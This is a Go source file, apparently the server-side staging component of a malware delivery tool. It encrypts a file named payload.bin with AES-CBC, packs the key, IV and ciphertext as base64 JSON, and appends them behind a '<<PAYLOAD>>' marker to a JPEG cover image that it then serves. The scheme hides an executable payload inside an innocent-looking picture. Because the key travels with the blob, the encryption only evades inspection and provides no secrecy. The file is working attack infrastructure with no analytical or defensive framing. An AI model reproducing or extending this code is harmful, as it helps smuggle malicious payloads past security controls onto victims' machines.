
package stage

import (
	"bytes"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"image"
	"image/color"
	"image/jpeg"
	"os"
	"path/filepath"
	"sync"
	"time"

	"server/crypto"
)

const Marker = "<<PAYLOAD>>"

const (
	coverName   = "cover.jpg"
	payloadName = "payload.bin"
	outputName  = "test.jpg"
)

var (
	mu       sync.Mutex
	dir      = "staging"
	cached   []byte
	cacheOK  bool
	cachePay time.Time
	cacheCov time.Time
)

func Init(path string) error {
	if path == "" {
		path = "staging"
	}
	dir = path
	if err := os.MkdirAll(dir, 0o755); err != nil {
		return fmt.Errorf("create staging dir: %w", err)
	}
	return nil
}

func Dir() string { return dir }

func CoverPath() string { return filepath.Join(dir, coverName) }

func PayloadPath() string { return filepath.Join(dir, payloadName) }

func OutputPath() string { return filepath.Join(dir, outputName) }

func statMod(path string) (time.Time, bool) {
	fi, err := os.Stat(path)
	if err != nil {
		return time.Time{}, false
	}
	return fi.ModTime(), true
}

func NeedBuild() bool {
	if !cacheOK {
		return true
	}
	pm, ok := statMod(PayloadPath())
	if !ok || !pm.Equal(cachePay) {
		return true
	}
	cm, ok := statMod(CoverPath())
	if !ok || !cm.Equal(cacheCov) {
		return true
	}
	return false
}

func Build() ([]byte, error) {
	mu.Lock()
	defer mu.Unlock()
	return buildLocked()
}

func Serve() ([]byte, error) {
	mu.Lock()
	defer mu.Unlock()

	if !NeedBuild() {
		return cached, nil
	}
	return buildLocked()
}

func buildLocked() ([]byte, error) {
	if err := os.MkdirAll(dir, 0o755); err != nil {
		return nil, fmt.Errorf("create staging dir: %w", err)
	}

	payloadPath := PayloadPath()
	if _, err := os.Stat(payloadPath); err != nil {
		return nil, fmt.Errorf("payload not found (%s) — задай его командой: stage payload <file>", payloadPath)
	}

	coverPath := CoverPath()
	if _, err := os.Stat(coverPath); err != nil {

		cover := generateCover()
		if err := os.WriteFile(coverPath, cover, 0o644); err != nil {
			return nil, fmt.Errorf("write default cover: %w", err)
		}
	}

	coverBytes, err := os.ReadFile(coverPath)
	if err != nil {
		return nil, fmt.Errorf("read cover: %w", err)
	}

	enc, err := crypto.EncryptFileAES_CBC(payloadPath, 32)
	if err != nil {
		return nil, fmt.Errorf("encrypt payload: %w", err)
	}

	payload := map[string]string{
		"key":  enc.Key,
		"iv":   enc.IV,
		"blob": enc.Blob,
	}
	jsonBytes, err := json.Marshal(payload)
	if err != nil {
		return nil, fmt.Errorf("marshal payload json: %w", err)
	}

	b64 := base64.StdEncoding.EncodeToString(jsonBytes)

	out := make([]byte, 0, len(coverBytes)+len(Marker)+len(b64))
	out = append(out, coverBytes...)
	out = append(out, Marker...)
	out = append(out, b64...)

	if err := os.WriteFile(OutputPath(), out, 0o644); err != nil {
		return nil, fmt.Errorf("write output image: %w", err)
	}

	cached = out
	cacheOK = true
	if m, ok := statMod(payloadPath); ok {
		cachePay = m
	}
	if m, ok := statMod(coverPath); ok {
		cacheCov = m
	}
	return out, nil
}

func generateCover() []byte {
	const w, h = 320, 240
	img := image.NewRGBA(image.Rect(0, 0, w, h))
	for y := 0; y < h; y++ {
		for x := 0; x < w; x++ {
			img.Set(x, y, color.RGBA{
				R: uint8(x * 255 / w),
				G: uint8(y * 255 / h),
				B: uint8((x + y) * 255 / (w + h)),
				A: 255,
			})
		}
	}
	var buf bytes.Buffer
	_ = jpeg.Encode(&buf, img, &jpeg.Options{Quality: 85})
	return buf.Bytes()
}
